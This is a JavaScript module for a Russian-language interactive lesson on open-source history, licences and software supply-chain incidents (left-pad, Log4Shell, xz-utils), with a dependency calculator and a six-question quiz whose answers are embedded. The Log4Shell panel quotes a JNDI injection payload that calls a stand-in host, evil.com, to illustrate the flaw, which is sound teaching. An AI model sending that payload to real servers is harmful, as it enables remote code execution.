window.ITH_LESSONS['37-open-source-and-package-ecosystems'] = {
  lead: 'Открытый код победил закрытые монополии 1990-х и стал фундаментом девяноста процентов коммерческого софта. Но вместе с пакетными менеджерами индустрия получила новую уязвимость: критическая инфраструктура планеты часто держится на одном бесплатном библиотечном файле и выгоревшем волонтёре.',
  html: `
    <section class="lesson-section">
      <h2 id="proprietary-wall">Стена 1980–90-х: закрытые монополии и изобретение велосипедов</h2>
      <p>В 1980-х софт продавался как закрытый чёрный ящик. Чтобы запустить веб-сервис в 1995 году, компания покупала проприетарный UNIX (Sun Solaris, HP-UX или IBM AIX), платный компилятор C, платную реляционную СУБД и закрытый сервер приложений. Исходный код был коммерческой тайной: если вы находили баг в библиотеке парсинга XML, вы не могли его исправить — оставалось писать в поддержку и ждать патча полгода.</p>
      <p>Хуже того, сотни компаний параллельно тратили миллионы долларов на написание одних и тех же базовых вещей — HTTP-серверов, криптографии, логгеров, сериализаторов JSON — просто потому, что чужой код был закрыт лицензиями.</p>
    </section>

    <section class="lesson-section">
      <h2 id="gnu-linux-packages">Прорыв: GNU, Linux, пермиссивные лицензии и пакетные менеджеры</h2>
      <p>Ответ вырос из двух разных идеологий, которые вместе перевернули экономику разработки:</p>
      <ol>
        <li><strong>Свободное ПО и копилефт (Ричард Столлман, GNU, 1983; GPL).</strong> Столлман запустил проект свободной UNIX-совместимой ОС (компилятор GCC, утилиты, редактор Emacs) и придумал юридический хак — лицензию <strong>GPL</strong>: код можно свободно брать и менять, но любая производная программа при распространении обязана оставаться открытой. В 1991 году студент <strong>Линус Торвальдс</strong> написал недостающее ядро <strong>Linux</strong> и выпустил его под GPLv2.</li>
        <li><strong>Open Source и пермиссивные лицензии (1998; MIT, BSD, Apache 2.0).</strong> Эрик Реймонд в эссе <em>«Собор и базар»</em> и основатели Open Source Initiative показали корпорациям прагматичную выгоду: открытый код — не политика, а более быстрый способ строить надёжную инфраструктуру. Пермиссивные лицензии (MIT, Apache 2.0) позволили компаниям свободно встраивать открытые библиотеки в коммерческие продукты без обязанности открывать собственный код.</li>
        <li><strong>Революция пакетных менеджеров (CPAN → PyPI → RubyGems → npm → Cargo).</strong> Вместо скачивания zip-архивов с сайтов и ручной сборки <code>./configure &amp;&amp; make</code> разработчик получил одну команду: <code>npm install</code> или <code>pip install</code>. Продукты перестали писать с нуля — их начали собирать как конструктор из сотен готовых блоков.</li>
      </ol>
      <p>По оценкам Synopsys (отчёты OSSRA), более 95% современных коммерческих кодовых баз содержат открытый код, причём в среднем от 70% до 80% объёма типичного веб-приложения составляют именно сторонние зависимости.</p>
    </section>

    <section class="lesson-section">
      <h2 id="supply-chain-crisis">Обратная сторона: транзитивные зависимости и три тревожных звонка</h2>
      <p>Когда вы добавляете в проект всего десять прямых библиотек, каждая из них тянет ещё по десять своих, а те — ещё глубже. В итоге в сборке оказываются сотни <strong>транзитивных зависимостей</strong>, авторов которых вы никогда не видели, но чей код исполняется с полными правами на ваших серверах и в CI. Знаменитый комикс <em>xkcd #2347 («Dependency»)</em> точно нарисовал эту конструкцию: гигантская башня современной цифровой экономики стоит на одном крошечном кирпичике, который с 2003 года бесплатно поддерживает какой-то человек из Небраски.</p>
      <p>За последнее десятилетие эта хрупкость прорвалась в трёх показательных инцидентах. Переключайте их ниже, чтобы разобрать механику каждого удара.</p>

      <div class="widget-card" id="supplyChainWidget">
        <div class="widget-header">
          <div>
            <div class="widget-title">Хроника атак и сбоев цепочки поставок: left-pad, Log4Shell и xz-utils</div>
            <div class="widget-subtitle">Выберите инцидент — посмотрите на точку отказа, радиус поражения и инженерные меры защиты</div>
          </div>
          <span class="badge badge-rose" id="scYearBadge">2016 · npm</span>
        </div>
        <div class="widget-body">
          <div class="tabs-bar" id="scTabs">
            <button type="button" class="tab-btn active" data-case="leftpad">left-pad (2016)</button>
            <button type="button" class="tab-btn" data-case="log4shell">Log4Shell (2021)</button>
            <button type="button" class="tab-btn" data-case="xz">xz-utils (2024)</button>
          </div>
          <div class="diagram-canvas">
            <svg class="arch-svg" id="scSvg" viewBox="0 0 780 150" role="img" aria-label="Цепочка распространения инцидента зависимостей"></svg>
          </div>
          <div class="diagram-inspector" id="scInspector"></div>
        </div>
      </div>

      <h3>Калькулятор неявного доверия</h3>
      <p>Прикиньте, скольким незнакомым мейнтейнерам вы автоматически выдаёте право исполнять код на вашем ноутбуке и в продакшене, добавляя «всего пару удобных пакетов».</p>

      <div class="widget-card" id="depTreeWidget">
        <div class="widget-header">
          <div>
            <div class="widget-title">Калькулятор дерева зависимостей и поверхности атаки</div>
            <div class="widget-subtitle">Задайте число прямых пакетов и экосистему — оцените реальный объём кода под капотом</div>
          </div>
          <span class="badge badge-accent" id="depRiskBadge">Оцениваем...</span>
        </div>
        <div class="widget-body">
          <div class="calc-controls">
            <div class="calc-field">
              <div class="calc-field-top">
                <label for="directDeps">Прямых пакетов в manifest (package.json / Cargo.toml)</label>
                <span class="calc-field-val" id="directDepsVal">20 шт.</span>
              </div>
              <input type="range" id="directDeps" min="5" max="60" step="5" value="20" />
            </div>
            <div class="calc-field">
              <div class="calc-field-top">
                <label for="ecoProfile">Профиль экосистемы (глубина графа)</label>
                <span class="calc-field-val" id="ecoProfileVal">npm / JS</span>
              </div>
              <input type="range" id="ecoProfile" min="0" max="2" step="1" value="0" />
            </div>
          </div>
          <div class="calc-metrics" id="depMetrics"></div>
          <div class="calc-verdict" id="depVerdict"></div>
        </div>
      </div>
    </section>

    <section class="lesson-section">
      <h2 id="maintainers-and-licenses">Выгорание мейнтейнеров и новая война лицензий (SSPL / BSL)</h2>
      <p>Атака на <code>xz-utils</code> в 2024 году вскрыла социальную трещину открытого кода. Сопровождающий критичной системной утилиты Лассе Коллин годами поддерживал её бесплатно в свободное время и открыто писал о выгорании. Злоумышленник (под псевдонимом <em>Jia Tan</em>) два года терпеливо присылал полезные патчи, одновременно с других фейковых аккаунтов давил на автора жалобами в рассылке, получил права со-мейнтейнера и внедрил сложнейший бэкдор в <code>sshd</code>. Спасла мир чистая случайность: инженер PostgreSQL Андрес Фройнд заметил, что SSH-логин на его тестовой машине стал на 500 миллисекунд медленнее.</p>
      <p>Параллельно вспыхнул экономический конфликт между создателями открытых баз данных и облачными гигантами. Когда AWS запустила управляемые сервисы поверх открытых MongoDB, Elastic, Redis и Terraform, компании-авторы заявили, что облака забирают всю прибыль, не финансируя разработку. В ответ многие проекты ушли от классических Open Source лицензий (Apache/MIT/BSD) к <strong>Source-Available</strong> лицензиям (<strong>SSPL</strong> у MongoDB и Redis, <strong>BSL</strong> у HashiCorp), запрещающим облакам продавать продукт как конкурирующий сервис. Сообщество ответило форками — так появились OpenSearch (от Elasticsearch), Valkey (от Redis) и OpenTofu (от Terraform).</p>
    </section>

    <section class="lesson-section">
      <h2 id="self-check">Проверка понимания: 6 вопросов по Open Source и цепочке поставок</h2>
      <p>Проверим понимание лицензий, пакетных экосистем и угроз supply chain.</p>

      <div class="widget-card" id="quizWidget">
        <div class="widget-header">
          <div>
            <div class="widget-title">Самопроверка по Уроку 37</div>
            <div class="widget-subtitle">6 вопросов с разбором инженерных причин</div>
          </div>
          <button type="button" class="btn btn-sm btn-secondary" id="quizResetBtn">Сбросить</button>
        </div>
        <div class="widget-body" id="quizContainer"></div>
      </div>
    </section>

    <section class="lesson-section">
      <h2 id="next-bridge">Что дальше: языки нового поколения (Go, Rust и TypeScript)</h2>
      <p>Открытые экосистемы и облачный масштаб 2010-х резко обострили боли старых языков программирования: C++ собирался по полчаса и плодил дыры памяти (которые потом приходилось ловить в критических библиотеках), Java/Python упирались в память или конкурентность, а гигантские фронтенды на JavaScript рассыпались без статических типов.</p>
      <p>В <strong>Уроке 38</strong> разберём, какую конкретную боль закрыл каждый из трёх главных языков 2010-х: Go, Rust и TypeScript.</p>

      <div class="callout callout-tip">
        <div class="callout-title">Мини-практика (5 минут в заметках)</div>
        <p>Откройте заметки (<kbd>N</kbd>) и составьте короткий чек-лист из 4 правил для своей команды: как защитить проект от инцидентов уровня <code>left-pad</code> и <code>xz-utils</code>, не отказываясь при этом от открытых библиотек? Подсказка: подумайте про lockfile, проверку хэшей, минимизацию мелких пакетов и аудит прав запуска CI.</p>
      </div>

      <div style="margin: 16px 0 24px;">
        <button type="button" class="btn btn-primary" id="practiceNotesBtn">Открыть заметки (N)</button>
      </div>

      <h3>Первоисточники к уроку</h3>
      <ul>
        <li><strong>Eric S. Raymond — «The Cathedral and the Bazaar» (1999)</strong> — эссе, объяснившее корпоративному миру, почему открытая модель разработки работает.</li>
        <li><strong>Nadia Eghbal — «Working in Public: The Making and Maintenance of Open Source Software» (2020)</strong> — трезвый разбор экономики и выгорания мейнтейнеров современной инфраструктуры.</li>
        <li><strong>Andres Freund — письмо в список рассылки oss-security «backdoor in upstream xz/liblzma leading to ssh server compromise» (29 марта 2024)</strong> — первоисточник обнаружения одной из самых изощрённых supply-chain атак в истории IT.</li>
      </ul>
    </section>
  `,

  mount(rootEl, helpers) {
    /* 1. Supply Chain Incident Blast Radius Explorer */
    const cases = {
      leftpad: {
        badge: '2016 · npm · 11 строк кода',
        nodes: ['Ваше приложение', 'Babel / React', 'left-pad (11 строк)', 'Снято с npm!'],
        title: 'Инцидент left-pad (март 2016): хрупкость микропакетов',
        vector: 'Юридический спор вокруг названия другого пакета (Kik) привёл к тому, что автор Азер Кочулу удалил все свои 273 пакета из npm, включая 11-строчную функцию выравнивания строк пробелами.',
        impact: 'За минуты сломались CI-сборки тысяч проектов по всему миру, включая React, Babel и Node.js-сервисы крупных корпораций.',
        defense: 'npm запретил простое удаление популярных пакетов спустя 72 часа. Командам урок: фиксировать lockfile (package-lock.json), поднимать приватное прокси-зеркало реестра и не тащить внешнюю зависимость ради 5 строк логики.'
      },
      log4shell: {
        badge: '2021 · Java / Log4j · CVSS 10.0',
        nodes: ['HTTP-заголовок', 'Java-сервис', 'log4j-core (транзитивный)', 'JNDI → RCE!'],
        title: 'Log4Shell / CVE-2021-44228 (декабрь 2021): скрытая фича в логгере',
        vector: 'Популярнейшая библиотека логирования Log4j умела прямо внутри строки лога выполнять подстановки JNDI/LDAP и подгружать удалённый Java-класс. Достаточно было передать <code>${jndi:ldap://evil.com/x}</code> в User-Agent.',
        impact: 'Сотни миллионов серверов (Minecraft, Apple iCloud, корпоративные ERP, облачные панели) оказались уязвимы к удалённому выполнению кода, часто даже не зная, что внутри их зависимостей спрятан Log4j.',
        defense: 'Генерация SBOM (Software Bill of Materials — полный список всех вложенных библиотек), автоматическое сканирование CVE, запрет исходящих сетевых соединений (egress filtering) с прикладных серверов.'
      },
      xz: {
        badge: '2024 · Linux / SSH · Социальная инженерия',
        nodes: ['2 года давления', 'Со-мейнтейнер Jia Tan', 'tarball xz-utils 5.6.0', 'Бэкдор в OpenSSH!'],
        title: 'Бэкдор в xz-utils / CVE-2024-3094 (март 2024): атака на выгорание',
        vector: 'Злоумышленник 2 года втирался в доверие к выгоревшему волонтёру, получил доступ к релизам библиотеки сжатия liblzma и спрятал бинарный бэкдор в тестовых файлах релизного архива (не в Git!), который подменял проверку ключа в OpenSSH.',
        impact: 'Если бы инженер PostgreSQL Андрес Фройнд случайно не расследовал лишние 500 мс задержки при SSH-логине, бэкдор попал бы в стабильные релизы Debian, Fedora и RHEL по всему миру.',
        defense: 'Воспроизводимые сборки из исходников Git (а не ручных архивов), финансирование и резервирование мейнтейнеров критичных пакетов, принцип наименьших привилегий и жёсткий аудит сборочных скриптов (m4/autotools).'
      }
    };

    const scSvg = rootEl.querySelector('#scSvg');
    const scInspector = rootEl.querySelector('#scInspector');
    const scBadge = rootEl.querySelector('#scYearBadge');
    const scBtns = rootEl.querySelectorAll('#scTabs .tab-btn');

    function renderCase(key) {
      const c = cases[key];
      if (!c) return;
      scBtns.forEach((b) => b.classList.toggle('active', b.dataset.case === key));
      if (scBadge) scBadge.textContent = c.badge;

      const xs = [20, 212, 404, 596];
      const arrows = [184, 376, 568]
        .map((x) => `<line class="svg-arrow" x1="${x}" y1="74" x2="${x + 26}" y2="74" marker-end="url(#scArr)" />`)
        .join('');
      const boxes = c.nodes
        .map((label, i) => {
          const isLast = i === 3;
          const stroke = isLast ? 'var(--rose)' : 'var(--border-strong)';
          const fill = isLast ? 'var(--rose-soft)' : 'var(--surface)';
          return `
            <g>
              <rect x="${xs[i]}" y="40" width="164" height="68" rx="10" style="fill:${fill}; stroke:${stroke}; stroke-width:${isLast ? 2.2 : 1.5};" />
              <text x="${xs[i] + 82}" y="78" text-anchor="middle" style="fill: var(--text); font-family: var(--font-sans); font-size: 12px; font-weight: 700;">${label}</text>
            </g>
          `;
        })
        .join('');

      scSvg.innerHTML = `
        <defs>
          <marker id="scArr" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="currentColor"></polygon>
          </marker>
        </defs>
        <g style="color: var(--text-muted);">${arrows}</g>
        ${boxes}
      `;

      scInspector.innerHTML = `
        <div class="inspector-head">
          <div class="inspector-title">${c.title}</div>
          <span class="badge badge-rose">Supply-chain урок</span>
        </div>
        <p style="margin: 0; font-size: 14px; color: var(--text-secondary);"><strong>Механика:</strong> ${c.vector}</p>
        <div class="inspector-grid">
          <div class="inspector-cell">
            <div class="inspector-cell-label" style="color: var(--rose);">Радиус поражения</div>
            <div>${c.impact}</div>
          </div>
          <div class="inspector-cell">
            <div class="inspector-cell-label" style="color: var(--emerald);">Инженерная защита</div>
            <div>${c.defense}</div>
          </div>
        </div>
      `;
    }

    scBtns.forEach((b) => b.addEventListener('click', () => renderCase(b.dataset.case)));
    if (scSvg) renderCase('leftpad');

    /* 2. Dependency Tree & Implicit Trust Calculator */
    const profiles = [
      { name: 'npm / JavaScript', mult: 14, maintRatio: 0.42, note: 'Культура микропакетов: 20 прямых библиотек легко тянут 250–300 транзитивных модулей.' },
      { name: 'PyPI / Python', mult: 5.5, maintRatio: 0.55, note: 'Пакеты крупнее, но часто содержат нативные C/C++ колёса (wheels) и сборочные скрипты.' },
      { name: 'Go / Rust (std + Cargo)', mult: 3.5, maintRatio: 0.6, note: 'Богатая стандартная библиотека (особенно в Go) и жёсткие lockfile по умолчанию заметно уменьшают граф.' }
    ];

    const directInput = rootEl.querySelector('#directDeps');
    const ecoInput = rootEl.querySelector('#ecoProfile');
    const directVal = rootEl.querySelector('#directDepsVal');
    const ecoVal = rootEl.querySelector('#ecoProfileVal');
    const depMetrics = rootEl.querySelector('#depMetrics');
    const depVerdict = rootEl.querySelector('#depVerdict');
    const depRiskBadge = rootEl.querySelector('#depRiskBadge');

    function renderDepTree() {
      const direct = Number(directInput.value);
      const prof = profiles[Number(ecoInput.value)];
      directVal.textContent = `${direct} шт.`;
      ecoVal.textContent = prof.name;

      const totalPkgs = Math.round(direct * prof.mult);
      const maintainers = Math.max(direct, Math.round(totalPkgs * prof.maintRatio));
      const annualAlerts = Math.max(2, Math.round(totalPkgs * 0.09));

      let risk = 'Управляемый граф';
      let badgeCls = 'badge badge-emerald';
      if (totalPkgs >= 300) {
        risk = 'Высокая поверхность атаки';
        badgeCls = 'badge badge-rose';
      } else if (totalPkgs >= 120) {
        risk = 'Нужен регулярный аудит';
        badgeCls = 'badge badge-accent';
      }

      if (depRiskBadge) {
        depRiskBadge.textContent = risk;
        depRiskBadge.className = badgeCls;
      }

      depMetrics.innerHTML = `
        <div class="metric-tile">
          <div class="metric-label">Всего пакетов в сборке</div>
          <div class="metric-value">~${totalPkgs}</div>
          <div class="metric-hint">включая транзитивные</div>
        </div>
        <div class="metric-tile">
          <div class="metric-label">Незнакомых мейнтейнеров</div>
          <div class="metric-value">~${maintainers}</div>
          <div class="metric-hint">кому вы неявно доверяете</div>
        </div>
        <div class="metric-tile">
          <div class="metric-label">Оценка CVE-обновлений / год</div>
          <div class="metric-value">~${annualAlerts}</div>
          <div class="metric-hint">требуют разбора в команде</div>
        </div>
      `;
      depVerdict.innerHTML = `<strong>Особенности ${prof.name}:</strong> ${prof.note} При ${totalPkgs} пакетах обязательны зафиксированный lockfile, автоматический аудит (Dependabot / Renovate) и проверка лицензий.`;
    }

    if (directInput && ecoInput) {
      [directInput, ecoInput].forEach((el) => el.addEventListener('input', renderDepTree));
      renderDepTree();
    }

    /* 3. Quiz (answers distributed: [0, 3, 1, 2, 1, 2]) */
    const quizData = [
      {
        q: '1. Чем принципиально отличается копилефт-лицензия (GPL) от пермиссивной лицензии (MIT / Apache 2.0)?',
        options: [
          'GPL требует, чтобы распространяемые производные работы тоже оставались открытыми под той же лицензией, а MIT/Apache позволяют встраивать код в закрытые коммерческие продукты',
          'Лицензия MIT запрещает использовать код в веб-проектах',
          'GPL допускает работу программы только на серверах Microsoft Windows',
          'Пермиссивные лицензии требуют платить автору процент от каждого скачивания'
        ],
        answer: 0,
        explanation: 'Пермиссивные лицензии (MIT, BSD, Apache 2.0) сняли юридический барьер для бизнеса и ускорили массовое проникновение открытых библиотек в коммерческий софт.'
      },
      {
        q: '2. Почему удаление одного 11-строчного пакета left-pad в 2016 году остановило сборки тысяч проектов по всему миру?',
        options: [
          'Потому что left-pad входил в ядро операционной системы Linux',
          'Потому что без left-pad перестал работать протокол DNS',
          'Потому что все программисты вручную скопировали эти 11 строк к себе в код',
          'Из-за глубоких транзитивных зависимостей: популярные инструменты (Babel, React) подтягивали left-pad из публичного реестра npm во время каждой свежей сборки'
        ],
        answer: 3,
        explanation: 'Большинство пострадавших команд даже не знали о существовании left-pad — пакет лежал глубоко в дереве зависимостей их инструментов сборки.'
      },
      {
        q: '3. Что делает уязвимости уровня Log4Shell (2021) настолько трудными для быстрого закрытия в крупных компаниях?',
        options: [
          'Невозможность перезагрузить Java-сервер без замены процессора',
          'То, что уязвимая библиотека часто спрятана глубоко внутри транзитивных зависимостей и сторонних продуктов, и без SBOM компании даже не знают, где именно она установлена',
          'Отсутствие шифрования HTTPS в протоколе Java',
          'Запрет обновлять библиотеки чаще одного раза в год'
        ],
        answer: 1,
        explanation: 'Именно после Log4Shell индустрия массово внедрила SBOM (Software Bill of Materials) — автоматический реестр всех вложенных компонентов в каждом артефакте.'
      },
      {
        q: '4. Какую системную слабость Open Source вскрыла атака на xz-utils в 2024 году?',
        options: [
          'Недостаточную скорость алгоритмов сжатия данных на процессорах ARM',
          'Несовместимость формата архивов tar с операционной системой Linux',
          'Выгорание одиноких неоплачиваемых мейнтейнеров критичной инфраструктуры, чем злоумышленник воспользовался с помощью двухлетней социальной инженерии',
          'Ошибку в компиляторе языка Rust'
        ],
        answer: 2,
        explanation: 'Критически важный софт, от которого зависят миллиардные корпорации, нередко держится на одном выгоревшем волонтёре без финансирования и второго проверяющего.'
      },
      {
        q: '5. Почему в последние годы авторы известных открытых продуктов (MongoDB, Redis, HashiCorp) переходили с классических Open Source лицензий на SSPL или BSL?',
        options: [
          'Чтобы запретить студентам и стартапам читать исходный код их продуктов',
          'Чтобы не позволить крупным облачным провайдерам продавать их открытый продукт как конкурирующий управляемый облачный сервис без отчислений авторам',
          'Потому что фонд Apache запретил использовать лицензию Apache 2.0 для баз данных',
          'Чтобы ускорить компиляцию кода за счёт сокращения текста лицензии'
        ],
        answer: 1,
        explanation: 'Конфликт вокруг монетизации открытой инфраструктуры в публичных облаках породил волну source-available лицензий и ответных открытых форков (OpenSearch, Valkey, OpenTofu).'
      },
      {
        q: '6. Какая базовая инженерная мера в первую очередь защищает сборку проекта от внезапной подмены минорной версии внешней зависимости?',
        options: [
          'Полный отказ от использования любых библиотек и написание ОС с нуля',
          'Запуск <code>npm install</code> или <code>pip install</code> без указания версий на каждом продакшен-сервере',
          'Фиксация точных версий и криптографических хэшей в lockfile, воспроизводимые сборки и регулярный аудит зависимостей',
          'Отключение системы контроля версий Git на время деплоя'
        ],
        answer: 2,
        explanation: 'Lockfile с хэшами гарантирует, что CI и коллеги получат ровно те же байты пакетов, которые были проверены, а не свежезалитую вредоносную версию.'
      }
    ];

    const quizContainer = rootEl.querySelector('#quizContainer');
    const quizResetBtn = rootEl.querySelector('#quizResetBtn');
    const answers = {};

    function renderQuiz() {
      if (!quizContainer) return;
      const answeredCount = Object.keys(answers).length;
      const correctCount = Object.entries(answers).filter(([idx, chosen]) => quizData[Number(idx)].answer === chosen).length;

      quizContainer.innerHTML =
        quizData
          .map((item, qIdx) => {
            const chosen = answers[qIdx];
            const isAnswered = chosen !== undefined;
            const optsHTML = item.options
              .map((opt, oIdx) => {
                let cls = 'quiz-opt';
                if (isAnswered) {
                  if (oIdx === item.answer) cls += ' correct';
                  else if (oIdx === chosen) cls += ' wrong';
                }
                return `<button type="button" class="${cls}" data-q="${qIdx}" data-o="${oIdx}" ${isAnswered ? 'disabled' : ''}>${opt}</button>`;
              })
              .join('');

            return `
              <div class="quiz-item">
                <div class="quiz-q">${item.q}</div>
                <div class="quiz-options">${optsHTML}</div>
                <div class="quiz-feedback ${isAnswered ? 'visible' : ''}">
                  <strong>${isAnswered && chosen === item.answer ? 'Верно.' : 'Не совсем.'}</strong> ${item.explanation}
                </div>
              </div>
            `;
          })
          .join('') +
        `<div class="quiz-score-bar"><span>Отвечено: ${answeredCount} / ${quizData.length}</span><span>Верных ответов: ${correctCount} / ${quizData.length}</span></div>`;

      quizContainer.querySelectorAll('.quiz-opt:not([disabled])').forEach((btn) => {
        btn.addEventListener('click', () => {
          answers[Number(btn.dataset.q)] = Number(btn.dataset.o);
          renderQuiz();
        });
      });
    }

    if (quizResetBtn) {
      quizResetBtn.addEventListener('click', () => {
        Object.keys(answers).forEach((k) => delete answers[k]);
        renderQuiz();
        if (helpers && helpers.showToast) helpers.showToast('Тест сброшен');
      });
    }
    renderQuiz();

    const practiceNotesBtn = rootEl.querySelector('#practiceNotesBtn');
    if (practiceNotesBtn) {
      practiceNotesBtn.addEventListener('click', () => {
        const btn = document.getElementById('notesToggleBtn');
        if (btn) btn.click();
      });
    }
  }
};
